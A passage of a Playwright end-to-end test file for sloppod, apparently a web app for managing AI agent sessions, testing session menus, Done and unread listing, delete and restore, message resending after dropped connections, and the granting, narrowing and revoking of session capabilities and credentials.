  await page.getByRole('menuitem', { name: 'Archive…' }).click();
  await page.getByRole('dialog').getByRole('button', { name: 'Archive' }).click();
  await page.getByTestId('archived').getByRole('button', { name: 'Resume' }).click();
  await expect(page.getByTestId('archived')).toHaveCount(0);
});

test("a session's context menu in the sidebar renames, pins, parks and wakes it", async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  const first = await createSession(page, 'Pin me in sloppod');
  await finishTurn(page);
  await rejectProposal(page, first);
  // Read, or it would stay listed with the running ones once parked.
  await readReply(page, first);
  const second = await createSession(page, 'Leave me in sloppod');
  await finishTurn(page);
  await rejectProposal(page, second);
  const row = (id: string) => page.locator(`[data-testid="session-row"][href="/sessions/${id}"]`);
  // Waking moves the row as the session starts, so a right click can land on one being replaced: it's tried again.
  const menu = async (id: string) => {
    await expect(async () => {
      await row(id).click({ button: 'right' });
      await expect(page.getByRole('menu')).toBeVisible({ timeout: 2000 });
    }).toPass();
  };
  const order = async () => {
    const hrefs = await page.getByTestId('session-row').evaluateAll((rows) => rows.map((row) => row.getAttribute('href')));
    return hrefs.indexOf(`/sessions/${first}`) < hrefs.indexOf(`/sessions/${second}`) ? [first, second] : [second, first];
  };
  // The newer one is listed first, until the other is pinned.
  await expect.poll(order).toEqual([second, first]);

  await menu(first);
  await expect(page.getByRole('menuitem', { name: 'Wake' })).toHaveCount(0);
  await page.getByRole('menuitem', { name: 'Pin', exact: true }).click();
  await expect(row(first).getByTestId('session-pinned')).toBeVisible();
  await expect.poll(order).toEqual([first, second]);

  await menu(first);
  await page.getByRole('menuitem', { name: 'Rename…' }).click();
  const dialog = page.getByRole('dialog');
  await dialog.getByRole('textbox').fill('Pinned and renamed');
  await dialog.getByRole('textbox').press('Enter');
  await expect(dialog).toHaveCount(0);
  await expect(row(first)).toContainText('Pinned and renamed');

  // Parking from the menu of a session that isn't open.
  await menu(first);
  await page.getByRole('menuitem', { name: 'Park' }).click();
  await expect(page.getByTestId('parked-sessions').locator(`[href="/sessions/${first}"]`)).toBeVisible();
  await menu(first);
  await expect(page.getByRole('menuitem', { name: 'Unpin' })).toBeVisible();
  await page.getByRole('menuitem', { name: 'Wake' }).click();
  await expect(page.getByTestId('parked-sessions').locator(`[href="/sessions/${first}"]`)).toHaveCount(0);
  await expect(page.getByTestId('session-list').locator(`[href="/sessions/${first}"]`)).toBeVisible();
  // Once it has started: a row that moves to another group takes its open menu with it.
  await expect(row(first).getByTestId('phase')).toHaveAttribute('data-phase', 'idle');

  await menu(first);
  await page.getByRole('menuitem', { name: 'Unpin' }).click();
  await expect(row(first).getByTestId('session-pinned')).toHaveCount(0);
});

test('a settled session shows under Done, and a message wakes it back into the list', async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  const id = await createSession(page, 'Land my pull request in sloppod');
  await finishTurn(page);
  await rejectProposal(page, id);
  await page.request.post(`/_mock/settle?session=${id}`);
  await expect(phase(page)).toHaveAttribute('data-phase', 'parked');
  const done = page.getByTestId('done-sessions');
  await expect(done.getByTestId('session-row').filter({ hasText: 'Land my pull' })).toBeVisible();
  await expect(page.getByTestId('parked-sessions').getByTestId('session-row').filter({ hasText: 'Land my pull' })).toHaveCount(0);
  await expect(page.getByTestId('session-list').getByTestId('session-row').filter({ hasText: 'Land my pull' })).toHaveCount(0);

  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('One more thing');
  await box.press('Enter');
  await expect(phase(page)).not.toHaveAttribute('data-phase', 'parked');
  await expect(done.getByTestId('session-row').filter({ hasText: 'Land my pull' })).toHaveCount(0);
  await expect(page.getByTestId('session-list').getByTestId('session-row').filter({ hasText: 'Land my pull' })).toBeVisible();
});

test('a session that declared itself done shows its summary under Done', async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  const id = await createSession(page, 'Look into settling in sloppod');
  await finishTurn(page);
  await rejectProposal(page, id);
  await page.request.post(`/_mock/settle?session=${id}&summary=${encodeURIComponent('Answered how settling works')}`);
  const row = page.getByTestId('done-sessions').locator(`[data-testid="session-row"][href="/sessions/${id}"]`);
  await expect(row.getByTestId('session-finish-summary')).toHaveText('Answered how settling works');

  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('One more thing to look at');
  await box.press('Enter');
  await expect(row).toHaveCount(0);
  await expect(page.getByTestId('session-finish-summary')).toHaveCount(0);
});

test('a session that declared itself done but has not settled is marked finished until something reaches it', async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  const id = await createSession(page, 'Look into finishing in sloppod');
  await finishTurn(page);
  await rejectProposal(page, id);
  await page.request.post(`/_mock/finish?session=${id}&summary=${encodeURIComponent('Answered how finishing works')}`);
  await expect(phase(page)).toHaveText('Finished');
  await expect(phase(page)).toHaveAttribute('title', /Answered how finishing works/);
  const row = page.locator(`[data-testid="session-row"][href="/sessions/${id}"]`);
  await expect(row.getByTestId('phase')).toHaveText('Finished');
  await expect(page.getByTestId('done-sessions')).toHaveCount(0);

  // The home page has it under Done, with its summary.
  await page.goto('/');
  const done = page.getByTestId('dashboard-done').getByTestId('dashboard-done-item').filter({ has: page.locator(`[href="/sessions/${id}"]`) });
  await expect(done.getByTestId('dashboard-summary')).toHaveText('Answered how finishing works');

  await row.click();
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('One more thing to look at');
  await box.press('Enter');
  await expect(phase(page)).not.toHaveText('Finished');
  await expect(row.getByTestId('phase')).not.toHaveText('Finished');
});

test('a session with a reply the user has not read is marked, and stays listed once settled until it is read', async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  const id = await createSession(page, 'Land my pull request in sloppod');
  await finishTurn(page);
  await rejectProposal(page, id);
  await readReply(page, id);
  const row = page.locator(`[data-testid="session-row"][href="/sessions/${id}"]`);
  await expect(row.getByTestId('session-unread')).toHaveCount(0);

  // Away from the session, its agent says one more thing and it settles: it stays in the list, marked, not under Done.
  await page.goto('/');
  await page.request.post(`/_mock/say?session=${id}&text=${encodeURIComponent('Merged, all done.')}`);
  await page.request.post(`/_mock/settle?session=${id}`);
  const listed = page.getByTestId('session-list').locator(`[data-testid="session-row"][href="/sessions/${id}"]`);
  await expect(listed.getByTestId('session-unread')).toBeVisible();
  await expect(page.getByTestId('done-sessions')).toHaveCount(0);

  // Marking it read puts it under Done.
  await expect(async () => {
    await listed.click({ button: 'right' });
    await expect(page.getByRole('menu')).toBeVisible({ timeout: 2000 });
  }).toPass();
  await page.getByRole('menuitem', { name: 'Mark as read' }).click();
  const done = page.getByTestId('done-sessions').locator(`[data-testid="session-row"][href="/sessions/${id}"]`);
  await expect(done).toBeVisible();
  await expect(done.getByTestId('session-unread')).toHaveCount(0);
  await expect(listed).toHaveCount(0);

  // So does reading it.
  await page.request.post(`/_mock/say?session=${id}&text=${encodeURIComponent('One more note.')}`);
  await expect(listed.getByTestId('session-unread')).toBeVisible();
  await listed.click();
  await expect(page.getByText('One more note.')).toBeInViewport();
  await expect(done).toBeVisible();
  await expect(done.getByTestId('session-unread')).toHaveCount(0);
});

test('marking a session read from a menu opened before more came to wait in it keeps what waits now', async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  const id = await createSession(page, 'Land my pull request in sloppod');
  await finishTurn(page);
  await rejectProposal(page, id);
  await page.goto('/');
  await page.request.post(`/_mock/say?session=${id}&text=${encodeURIComponent('Merged, all done.')}`);
  await page.request.post(`/_mock/highlight?session=${id}`);
  const listed = page.getByTestId('dashboard').locator(`[data-testid="session-row"][href="/sessions/${id}"]`);
  await expect(listed.getByTestId('session-unread')).toBeVisible();
  await expect(listed.getByTestId('session-waiting')).toHaveText('Waiting on you: 1 highlight');

  await expect(async () => {
    await listed.click({ button: 'right' });
    await expect(page.getByRole('menu')).toBeVisible({ timeout: 2000 });
  }).toPass();
  // Another highlight comes while the menu is open: marking it read doesn't take the list back to the menu's view.
  await page.request.post(`/_mock/highlight?session=${id}`);
  await expect(listed.getByTestId('session-waiting')).toHaveText('Waiting on you: 2 highlights');
  await page.getByRole('menuitem', { name: 'Mark as read' }).click();
  await expect(listed.getByTestId('session-unread')).toHaveCount(0);
  await expect(listed.getByTestId('session-waiting')).toHaveText('Waiting on you: 2 highlights');
});

test('a settled session whose snoozed highlight comes back is listed as waiting on the user, not under Done', async ({ page }) => {
  await page.setViewportSize({ width: 1920, height: 1000 });
  const id = await createSession(page, 'Highlight: Check the CI run in sloppod');
  await expect(page.getByTestId('side-panel').getByTestId('highlight-item')).toHaveCount(1);
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');
  const [highlight] = await (await page.request.get(`/api/v1/sessions/${id}/highlights`)).json();
  await page.request.post(`/api/v1/sessions/${id}/highlights/${highlight.id}/snooze`, {
    data: { until: new Date(Date.now() + 8000).toISOString() },
  });
  await page.request.post(`/_mock/settle?session=${id}`);
  const done = page.getByTestId('done-sessions').locator(`[data-testid="session-row"][href="/sessions/${id}"]`);
  const listed = page.getByTestId('session-list').locator(`[data-testid="session-row"][href="/sessions/${id}"]`);
  // Put aside while it's snoozed.
  await expect(done).toBeVisible();
  await expect(listed).toHaveCount(0);

  // Back in the list once its time passes, parked as it is.
  await expect(listed).toBeVisible();
  await expect(done).toHaveCount(0);
  await expect(phase(page)).toHaveAttribute('data-phase', 'parked');
});

test('wakes a parked session from the session menu', async ({ page }) => {
  await createSession(page, 'Park and wake me in sloppod');
  await finishTurn(page);
  await page.getByRole('button', { name: 'Session actions' }).click();
  await page.getByRole('menuitem', { name: 'Park' }).click();
  await expect(phase(page)).toHaveAttribute('data-phase', 'parked');
  await page.getByRole('button', { name: 'Session actions' }).click();
  await page.getByRole('menuitem', { name: 'Wake' }).click();
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');
});

test('a list fetched before a delete, arriving late, leaves the session deleted', async ({ page }) => {
  await createSession(page, 'Remove this while a list is on its way');
  await finishTurn(page);
  const rows = page.getByTestId('session-row').filter({ hasText: 'Remove this while' });

  // Hold the next list, fetched while the session still exists, until after a newer one has arrived.
  let release: (() => void) | undefined;
  const released = new Promise<void>((resolve) => (release = resolve));
  let holding = false;
  await page.route('**/api/v1/sessions', async (route) => {
    if (holding || route.request().method() !== 'GET') return route.fallback();
    holding = true;
    const stale = await (await route.fetch()).json();
    await released;
    await route.fulfill({ json: stale });
  });
  await page.request.post('/_mock/drop');
  await expect.poll(() => holding).toBe(true);

  await page.getByRole('button', { name: 'Session actions' }).click();
  await page.getByRole('menuitem', { name: 'Delete session' }).click();
  await page.getByRole('button', { name: 'Delete', exact: true }).click();
  await expect(page).toHaveURL(/\/$/);
  const newer = page.waitForResponse((response) => response.url().endsWith('/api/v1/sessions') && response.status() === 200);
  await page.request.post('/_mock/drop');
  await newer;
  await expect(rows).toHaveCount(0);

  const late = page.waitForResponse((response) => response.url().endsWith('/api/v1/sessions'));
  release!();
  await late;
  // Checked once, not retried: a later fetch would hide a session the late list put back.
  await page.waitForTimeout(300);
  expect(await rows.count()).toBe(0);
});

test('a deleted session can be restored from Settings', async ({ page }) => {
  const id = await createSession(page, 'Delete me in sloppod, then restore me');
  await finishTurn(page);
  await page.getByRole('button', { name: 'Session actions' }).click();
  await page.getByRole('menuitem', { name: 'Delete session' }).click();
  await expect(page.getByText('you can restore it from Settings')).toBeVisible();
  await page.getByRole('button', { name: 'Delete', exact: true }).click();
  await expect(page).toHaveURL(/\/$/);
  await expect(page.getByTestId('session-row').filter({ hasText: 'Delete me' })).toHaveCount(0);

  // Deleted, it stays parked until it's restored.
  expect((await page.request.post(`/api/v1/sessions/${id}/wake`)).status()).toBe(409);

  await page.goto('/settings');
  const deleted = page.getByTestId('deleted-sessions').getByTestId('deleted-session');
  await expect(deleted.filter({ hasText: 'Delete me' })).toBeVisible();
  await deleted.filter({ hasText: 'Delete me' }).getByRole('button', { name: 'Restore' }).click();
  await expect(deleted.filter({ hasText: 'Delete me' })).toHaveCount(0);

  // Back among the sessions, parked.
  const session: { phase: string; deleted_at?: string } = await (await page.request.get(`/api/v1/sessions/${id}`)).json();
  expect(session.phase).toBe('parked');
  expect(session.deleted_at).toBeUndefined();
});

test('a message cut off by a dropped connection is sent again, once', async ({ page }) => {
  await createSession(page, 'Keep my messages in sloppod');
  await finishTurn(page);
  await page.request.post('/_mock/drop-next-prompt?when=before');
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('Did this arrive?');
  await box.press('Enter');

  await expect(userMessages(page).filter({ hasText: 'Did this arrive?' })).toHaveCount(1);
  await expect(page.getByTestId('reconnecting')).toBeHidden();
  await expect(box).toHaveValue('');
  // Still once while the turn it started runs.
  await expect(phase(page)).not.toHaveAttribute('data-phase', 'idle');
  await page.waitForTimeout(500);
  await expect(userMessages(page).filter({ hasText: 'Did this arrive?' })).toHaveCount(1);
});

test('a message that arrived before the connection dropped is not put back', async ({ page }) => {
  await createSession(page, 'Do not repeat my messages in sloppod');
  await finishTurn(page);
  await page.request.post('/_mock/drop-next-prompt?when=after');
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('This one arrived');
  await box.press('Enter');

  await expect(page.getByTestId('reconnecting')).toBeVisible();
  await expect(page.getByTestId('reconnecting')).toBeHidden();
  await expect(userMessages(page).filter({ hasText: 'This one arrived' })).toHaveCount(1);
  await expect(box).toHaveValue('');
});

test('a message taken behind a turn is not sent again after its queue notice was lost', async ({ page }) => {
  await createSession(page, 'Queue behind a turn in sloppod');
  // The turn waits on a permission request, so it's still running.
  await expect(permissionCard(page)).toBeVisible();
  await page.request.post('/_mock/drop-next-prompt?when=after');
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('Behind the turn');
  await box.press('Enter');

  await expect(page.getByTestId('reconnecting')).toBeHidden();
  const queued = page.getByTestId('queued-message').filter({ hasText: 'Behind the turn' });
  await expect(queued).toHaveCount(1);
  await page.waitForTimeout(500);
  await expect(queued).toHaveCount(1);
});

test('a message that fails to arrive is kept apart from the draft', async ({ page }) => {
  await createSession(page, 'Lose a message in sloppod');
  await finishTurn(page);
  await page.request.post('/_mock/drop-next-prompt?when=before');
  await page.request.post('/_mock/fail-next-prompt');
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('Lost one');
  await box.press('Enter');
  await box.fill('My draft');

  const undelivered = page.getByTestId('undelivered-message');
  await expect(undelivered).toContainText('Lost one');
  await expect(box).toHaveValue('My draft');
  await undelivered.getByRole('button', { name: 'Put back' }).click();
  await expect(box).toHaveValue('My draft\n\nLost one');
  await expect(undelivered).toHaveCount(0);
});

test('lists the session grants from the session menu', async ({ page }) => {
  await createSession(page, 'Fix the build in bo0tzz/sloppod');
  await (await sessionDetails(page)).getByRole('button', { name: 'Manage grants' }).click();
  const grants = page.getByTestId('grants');
  await expect(grants.getByText("Claude's API, with the first of the owner's Claude accounts this grant names.")).toBeVisible();
  // The description is Markdown: the branch is code, not backticks (#292).
  const repo = grants.getByTestId('grant-repo');
  await expect(repo).toContainText('bo0tzz/sloppod: read, and push the session branch');
  await expect(repo.locator('code')).toContainText('sloppod/');
});

async function addCredential(page: Page, kind: string, name: string) {
  const response = await page.request.post('/api/v1/credentials', { data: { kind, name, secret: `secret-${name}`, config: {} } });
  return ((await response.json()) as { id: string }).id;
}

async function openGrants(page: Page) {
  await (await sessionDetails(page)).getByRole('button', { name: 'Manage grants' }).click();
  return page.getByTestId('grants');
}

test("a model grant names the user's accounts, and the user picks which one it uses", async ({ page }) => {
  const work = await addCredential(page, 'claude', 'Work');
  const spare = await addCredential(page, 'claude', 'Spare');
  try {
    await createSession(page, 'Fix the build in bo0tzz/sloppod');
    const model = (await openGrants(page)).getByTestId('grant-model');
    // Made with all of the user's Claude accounts, the default first.
    const accounts = model.getByTestId('grant-account');
    await expect(accounts).toHaveCount(3);
    await expect(accounts.nth(0)).toContainText('Personal');
    await expect(accounts.nth(0)).toContainText('used first');

    // The third goes to the front, the others keep their order.
    const changing = page.waitForRequest((request) => request.method() === 'PATCH');
    await accounts.nth(2).getByRole('button', { name: 'Use first' }).click();
    const sent = (await changing).postDataJSON().credentials;
    expect(sent[0]).toBe(spare);
    expect(sent[2]).toBe(work);
    await expect(accounts.nth(0)).toContainText('Spare');
    await expect(accounts.nth(0)).toContainText('used first');
    await expect(accounts.nth(1)).toContainText('Personal');

    await accounts.nth(1).getByRole('button', { name: 'Remove' }).click();
    await expect(accounts).toHaveCount(2);
    await accounts.nth(1).getByRole('button', { name: 'Remove' }).click();
    await expect(accounts).toHaveCount(1);
    await expect(accounts.nth(0)).toContainText('Spare');
    // The last account can't be removed, and one removed can be added back.
    await expect(accounts.getByRole('button', { name: 'Remove' })).toHaveCount(0);
    await model.getByRole('combobox', { name: 'Add an account' }).click();
    await page.getByRole('option', { name: 'Personal' }).click();
    await expect(accounts).toHaveCount(2);
    await expect(accounts.nth(1)).toContainText('Personal');
  } finally {
    for (const id of [work, spare]) await page.request.delete(`/api/v1/credentials/${id}`);
  }
});

test('a model grant whose accounts were all deleted is given another', async ({ page }) => {
  const temporary = await addCredential(page, 'claude', 'Temporary');
  try {
    const id = await createSession(page, 'Fix the build in bo0tzz/sloppod');
    const session = await (await page.request.get(`/api/v1/sessions/${id}`)).json();
    const grant = session.grants.find((g: { capability: string }) => g.capability === 'model');
    await page.request.patch(`/api/v1/sessions/${id}/grants/${grant.id}`, { data: { credentials: [temporary] } });
  } finally {
    await page.request.delete(`/api/v1/credentials/${temporary}`);
  }
  const model = (await openGrants(page)).getByTestId('grant-model');
  const accounts = model.getByTestId('grant-account');
  await expect(accounts).toHaveCount(1);
  await expect(accounts.nth(0)).toContainText('A deleted account');
  const changing = page.waitForRequest((request) => request.method() === 'PATCH');
  await model.getByRole('combobox', { name: 'Add an account' }).click();
  await page.getByRole('option', { name: 'Personal' }).click();
  expect((await changing).postDataJSON().credentials).toHaveLength(1);
  await expect(accounts).toHaveCount(1);
  await expect(accounts.nth(0)).toContainText('Personal');
  await expect(accounts.nth(0)).toContainText('used first');
});

test('a grant made before the user had an account of its kind is given one later', async ({ page }) => {
  await createSession(page, 'Fix the build in bo0tzz/sloppod');
  let grants = await openGrants(page);
  const add = grants.getByTestId('add-grant');
  await add.getByRole('combobox', { name: 'Grant' }).click();
  await page.getByRole('option', { name: 'codex' }).click();
  await add.getByRole('button', { name: 'Grant' }).click();
  await expect(grants.getByTestId('grant-codex').getByTestId('grant-account-default')).toBeVisible();
  await page.keyboard.press('Escape');
  const login = await addCredential(page, 'chatgpt', 'Reviews');
  try {
    grants = await openGrants(page);
    const codex = grants.getByTestId('grant-codex');
    await codex.getByRole('combobox', { name: 'Add an account' }).click();
    await page.getByRole('option', { name: 'Reviews' }).click();
    await expect(codex.getByTestId('grant-account')).toContainText('Reviews');
    await expect(codex.getByTestId('grant-account-default')).toHaveCount(0);
  } finally {
    await page.request.delete(`/api/v1/credentials/${login}`);
  }
});

test('grants, narrows, times and revokes the grants of a running session', async ({ page }) => {
  await createSession(page, 'Fix the build in bo0tzz/sloppod');
  // The agent's first turn ends before anything is granted: a notice reaches a turn that's still running only when it
  // takes it, which a turn waiting on a permission request doesn't, so whether the last one showed depended on timing.
  await finishTurn(page);
  await (await sessionDetails(page)).getByRole('button', { name: 'Manage grants' }).click();
  const grants = page.getByTestId('grants');

  const add = grants.getByTestId('add-grant');
  await add.getByRole('combobox', { name: 'Grant' }).click();
  await page.getByRole('option', { name: 'codex' }).click();
  await add.getByRole('combobox', { name: 'Runs out' }).click();
  await page.getByRole('option', { name: 'In an hour' }).click();
  await add.getByRole('button', { name: 'Grant' }).click();
  const codex = grants.getByTestId('grant-codex');
  await expect(codex).toContainText("Codex's API");
  await expect(codex).toContainText('Runs out');
  // One that doesn't run out says so, rather than saying nothing.
  await expect(grants.getByTestId('grant-packages')).toContainText("Doesn't run out");
  await expect(codex).not.toContainText("Doesn't run out");
  // web:read, on from the start without an expiry, runs out a day after it was last used (ADR 11), and says so.
  const web = grants.getByTestId('grant-web:read');
  await expect(web).toContainText('read only');
  await expect(web).toContainText('unless used');

  const repo = grants.getByTestId('grant-repo');
  // The description is Markdown: the branch shows as code, not as backticks (#292).
  await expect(repo.locator('code').first()).toContainText('sloppod/');
  await repo.getByRole('button', { name: 'Change repo' }).click();
  await page.getByRole('menuitem', { name: 'Make read only' }).click();
  await expect(repo).toContainText('bo0tzz/sloppod: read only.');
  await repo.getByRole('button', { name: 'Change repo' }).click();
  await expect(page.getByRole('menuitem', { name: 'Runs out in a day' })).toBeVisible();
  await expect(page.getByRole('menuitem', { name: 'Make read only' })).toHaveCount(0);
  await page.keyboard.press('Escape');

  await grants.getByTestId('grant-packages').getByRole('button', { name: 'Revoke' }).click();
  await expect(grants.getByTestId('grant-packages')).toHaveCount(0);
  await expect(page.getByText("sloppod: the user revoked this session's grant packages.")).toBeVisible();
});

test('grants the ability to start sub-sessions, revokes it, and grants it again', async ({ page }) => {
  await createSession(page, 'Fix the build in bo0tzz/sloppod');
  const grants = await openGrants(page);
  // A session starts without it unless the user turned it on (ADR 27, 2026-12-14).
  await expect(grants.getByTestId('grant-subsessions')).toHaveCount(0);
  const add = grants.getByTestId('add-grant');
  const grant = async () => {
    await add.getByRole('combobox', { name: 'Grant' }).click();
    await page.getByRole('option', { name: 'subsessions' }).click();
    await add.getByRole('button', { name: 'Grant' }).click();
    await expect(grants.getByTestId('grant-subsessions')).toContainText('Start sub-sessions');
  };
  await grant();
  await grants.getByTestId('grant-subsessions').getByRole('button', { name: 'Revoke' }).click();
  await expect(grants.getByTestId('grant-subsessions')).toHaveCount(0);
  // It's offered again, so a session that lost it can get it back.
  await grant();
});

test("grants reading the user's other sessions' histories, revokes it, and grants it again", async ({ page }) => {
  await createSession(page, 'Fix the build in bo0tzz/sloppod');
  const grants = await openGrants(page);
  // A new session starts with it.
  await expect(grants.getByTestId('grant-history')).toContainText("other sessions' histories");
  await grants.getByTestId('grant-history').getByRole('button', { name: 'Revoke' }).click();
  await expect(grants.getByTestId('grant-history')).toHaveCount(0);
  const add = grants.getByTestId('add-grant');
  await add.getByRole('combobox', { name: 'Grant' }).click();
  await page.getByRole('option', { name: 'history' }).click();
  await add.getByRole('button', { name: 'Grant' }).click();
  await expect(grants.getByTestId('grant-history')).toContainText("other sessions' histories");
});

test('grants a session one of the work graphs at a level', async ({ page }) => {
  await createSession(page, 'Fix the build in bo0tzz/sloppod');
  await (await sessionDetails(page)).getByRole('button', { name: 'Manage grants' }).click();
  const grants = page.getByTestId('grants');
  // While the user has one graph it starts with it; once other tests in the same worker have made more, it starts
  // with none. Revoked, it can be granted again at a level.
  await expect(grants.getByTestId('grant-memory')).toBeVisible();
  if ((await grants.getByTestId('grant-work').count()) > 0) {
    await grants.getByTestId('grant-work').getByRole('button', { name: 'Revoke' }).click();
  }
  await expect(grants.getByTestId('grant-work')).toHaveCount(0);
  const add = grants.getByTestId('add-grant');
  await add.getByRole('combobox', { name: 'Grant' }).click();
  await page.getByRole('option', { name: 'work' }).click();
  // A graph has to be chosen first.
  await expect(add.getByRole('button', { name: 'Grant' })).toBeDisabled();
  await add.getByRole('combobox', { name: 'Graph' }).click();
  await page.getByRole('option', { name: 'sloppod' }).click();
  await add.getByRole('combobox', { name: 'Level' }).click();
  await page.getByRole('option', { name: 'Plan' }).click();
  await add.getByRole('button', { name: 'Grant' }).click();
  await expect(grants.getByTestId('grant-work')).toContainText('The work graph sloppod');
  await expect(grants.getByTestId('grant-work')).toContainText('propose plan changes');
  // The granted graph isn't offered again; work is, only while other graphs (from other tests) are left.
  await add.getByRole('combobox', { name: 'Grant' }).click();
  const work = page.getByRole('option', { name: 'work' });
  if ((await work.count()) > 0) {
    await work.click();
    await add.getByRole('combobox', { name: 'Graph' }).click();
    await expect(page.getByRole('option', { name: 'sloppod', exact: true })).toHaveCount(0);
  }
});

test('a grant gets a new expiry, and a refused change can be tried again', async ({ page }) => {
  await createSession(page, 'Fix the build in bo0tzz/sloppod');
  await (await sessionDetails(page)).getByRole('button', { name: 'Manage grants' }).click();
  const model = page.getByTestId('grants').getByTestId('grant-model');

  const runsOut = async (choice: string) => {
    await model.getByRole('button', { name: 'Change model' }).click();
    await page.getByRole('menuitem', { name: choice }).click();
  };
  await runsOut('Runs out in a day');
  await expect(model).toContainText('Runs out');

  let refused = false;
  await page.route('**/api/v1/sessions/*/grants/*', async (route) => {
    if (refused) return route.fallback();
    refused = true;
    await route.fulfill({ status: 503, contentType: 'application/json', body: JSON.stringify({ error: { code: 'unavailable', message: 'try again' } }) });
  });
  await runsOut('Never runs out');
  await expect(page.getByTestId('grants').getByText('try again')).toBeVisible();
  await expect(model).toContainText('Runs out');

  await runsOut('Never runs out');
  await expect(model).not.toContainText('Runs out');
});

test("adds a capability of one's own, grants it to a session, and deletes it", async ({ page }) => {
  await page.goto('/settings');
  const section = page.getByTestId('capabilities');
  await expect(section).toContainText('No capability of your own yet.');
  const fill = async (name: string, url = 'https://logs.example.com/mcp') => {
    await section.getByRole('button', { name: 'Add capability' }).click();
    await section.getByLabel('Name', { exact: true }).fill(name);
    await section.getByLabel('Description', { exact: true }).fill("Search the cluster's logs");
    await section.getByLabel('MCP server URL').fill(url);
    await section.getByRole('button', { name: 'Save' }).click();
  };

  // A name a built-in has, and one with credentials in its URL, are refused with the runtime's reason.
  await fill('docs');
  await expect(section.getByText('docs is a name sloppod uses')).toBeVisible();
  await section.getByLabel('Name', { exact: true }).fill('victorialogs');
  await section.getByLabel('MCP server URL').fill('https://user:pass@logs.example.com/mcp');
  await section.getByRole('button', { name: 'Save' }).click();
  await expect(section.getByText('must not have credentials')).toBeVisible();
  await section.getByLabel('MCP server URL').fill('https://logs.example.com/mcp');
  await section.getByRole('button', { name: 'Save' }).click();
  const listed = section.getByTestId('capability');
  await expect(listed).toHaveCount(1);
  await expect(listed).toContainText('victorialogs');
  await expect(listed).toContainText("Search the cluster's logs");
  await expect(listed).toContainText('https://logs.example.com/mcp');

  // A name that is taken is refused.
  await fill('victorialogs');
  await expect(section.getByText('already have a capability called victorialogs')).toBeVisible();
  await section.getByRole('button', { name: 'Cancel' }).click();

  // It's offered when granting, after the built-ins, and its description shows like any grant's.
  await createSession(page, 'Fix the build in bo0tzz/sloppod');
  await (await sessionDetails(page)).getByRole('button', { name: 'Manage grants' }).click();
  const grants = page.getByTestId('grants');
  await grants.getByTestId('add-grant').getByRole('combobox', { name: 'Grant' }).click();
  await page.getByRole('option', { name: 'victorialogs' }).click();
  await grants.getByTestId('add-grant').getByRole('button', { name: 'Grant' }).click();
  const granted = grants.getByTestId('grant-victorialogs');
  await expect(granted).toContainText("Search the cluster's logs");

  // Deleting it takes it out of the list, with a confirmation.
  await page.goto('/settings');
  await section.getByRole('button', { name: 'Delete victorialogs' }).click();
  await page.getByRole('button', { name: 'Delete', exact: true }).click();
  await expect(section.getByTestId('capability')).toHaveCount(0);
  await expect(section).toContainText('No capability of your own yet.');
});

test('an Add form comes into view, with its name focused, and Esc leaves it', async ({ page }) => {
  // On a phone, a form that opens below the fold looks like the tap did nothing (#370).
  await page.setViewportSize({ width: 390, height: 844 });
  await page.goto('/settings');
  const section = page.getByTestId('credentials-claude');
  await section.getByRole('button', { name: 'Add Claude account' }).click();
  const form = section.locator('form');
  await expect(form).toBeInViewport();
  await expect(form.getByRole('textbox', { name: 'Name' })).toBeFocused();
  await page.keyboard.press('Escape');
  await expect(form).toHaveCount(0);
  await expect(section.getByRole('button', { name: 'Add Claude account' })).toBeVisible();
});

test('Settings groups its sections, and the nav goes to each', async ({ page }) => {
  await page.goto('/settings');
  const nav = page.getByTestId('settings-nav');
  await expect(page.getByTestId('settings-group-defaults')).toContainText('Defaults for new sessions');
  await nav.getByRole('button', { name: 'Credentials' }).click();
  await expect(page.getByTestId('credentials-claude')).toBeInViewport();
  await nav.getByRole('button', { name: 'Capabilities' }).click();
  await expect(page.getByTestId('capabilities')).toBeInViewport();
  await nav.getByRole('button', { name: 'Sessions' }).click();
  await expect(page.getByTestId('storage')).toBeInViewport();
  await nav.getByRole('button', { name: 'Defaults' }).click();
  await expect(page.getByTestId('timezone-setting')).toBeInViewport();

  // Keyboard too: focus goes with the navigation, so Tab carries on inside the group (#370).
  const credentials = nav.getByRole('button', { name: 'Credentials' });
  await credentials.focus();
  await page.keyboard.press('Enter');
  await expect(page.getByTestId('settings-group-credentials-heading')).toBeFocused();
  await page.keyboard.press('Tab');
  await expect
    .poll(async () => page.evaluate(() => document.activeElement?.closest('[data-testid="settings-group-credentials"]') !== null))
    .toBe(true);
});

test('a token for a capability is added in settings and chosen for the capability', async ({ page }) => {
  await page.goto('/settings');
  const tokens = page.getByTestId('credentials-token');
  await tokens.getByRole('button', { name: 'Add token' }).click();
  await tokens.getByLabel('Name', { exact: true }).fill('logs key');
  await tokens.getByLabel('Header').fill('X-API-Key');
  await tokens.getByLabel('Token', { exact: true }).fill('secret');
  await tokens.getByRole('button', { name: 'Save' }).click();
  await expect(tokens.getByTestId('credential')).toContainText('logs key');
  // As the runtime keeps it: header names are lowercased.
  await expect(tokens.getByTestId('credential')).toContainText('Header: x-api-key');

  const section = page.getByTestId('capabilities');
  await section.getByRole('button', { name: 'Add capability' }).click();
  await section.getByLabel('Name', { exact: true }).fill('metrics');
  await section.getByLabel('Description', { exact: true }).fill('Query the metrics');
  await section.getByLabel('MCP server URL').fill('https://metrics.example.com/mcp');
  await section.getByRole('combobox', { name: 'Token' }).click();
  await page.getByRole('option', { name: 'logs key' }).click();
  await section.getByRole('button', { name: 'Save' }).click();
  await expect(section.getByTestId('capability')).toContainText('Token: logs key');

  // Deleting the token says what it does to the capability that sends it, and detaches it there, as the runtime's
  // foreign key does.
  await tokens.getByRole('button', { name: 'Delete logs key' }).click();
